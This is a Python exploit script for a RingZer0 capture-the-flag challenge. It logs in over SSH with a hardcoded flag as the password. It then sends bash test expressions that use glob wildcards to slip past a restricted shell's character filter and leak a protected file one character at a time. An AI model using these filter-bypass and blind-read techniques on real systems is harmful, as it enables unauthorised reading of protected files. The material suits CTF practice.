#!/usr/bin/env python3
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10253
USER = "level6"
PASSWORD = "FLAG-PcttpB5gR3faGUnuf6i1VP90ZMj42IEn"


def read_until_prompt(chan, seconds=4.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            text = "".join(chunks)
            if "Your input:" in text:
                return text
        time.sleep(0.05)
    return "".join(chunks)


def connect():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOST, port=PORT, username=USER, password=PASSWORD, look_for_keys=False, allow_agent=False, timeout=20)
    chan = client.invoke_shell(term="vt100", width=180, height=60)
    read_until_prompt(chan)
    return client, chan


def run(chan, line):
    chan.sendall(line + "\n")
    out = read_until_prompt(chan, 4.0)
    return "Exit status: 0" in out, "Restricted characters" in out, out.replace("\r", "").replace("\n", "|")


def main():
    client, chan = connect()
    tests = [
        "[[ a == a ]]",
        "[[ a == c ]]",
        "[[ -r /???/??????/???????? ]]",
        "[[ -r /????/??????/???????? ]]",
        "[[ -r /???/??????/* ]]",
        "[[ $(</???/??????/????????) == FLAG-* ]]",
        "[[ $(</???/??????/????????) < G ]]",
        "[[ $(</???/??????/????????) < E ]]",
        "[[ $(</???/??????/????????) > E ]]",
        "a=$(</???/??????/????????);[[ ${a:0:1} < G ]]",
        "a=$(</???/??????/????????);[[ ${a:0:1} < E ]]",
        "a=$(</???/??????/????????);[[ ${a:5:1} < m ]]",
    ]
    for line in tests:
        ok, blocked, out = run(chan, line)
        print(f"LINE={line!r} OK={ok} BLOCKED={blocked} OUT={out[:320]}")
    chan.close()
    client.close()


if __name__ == "__main__":
    main()
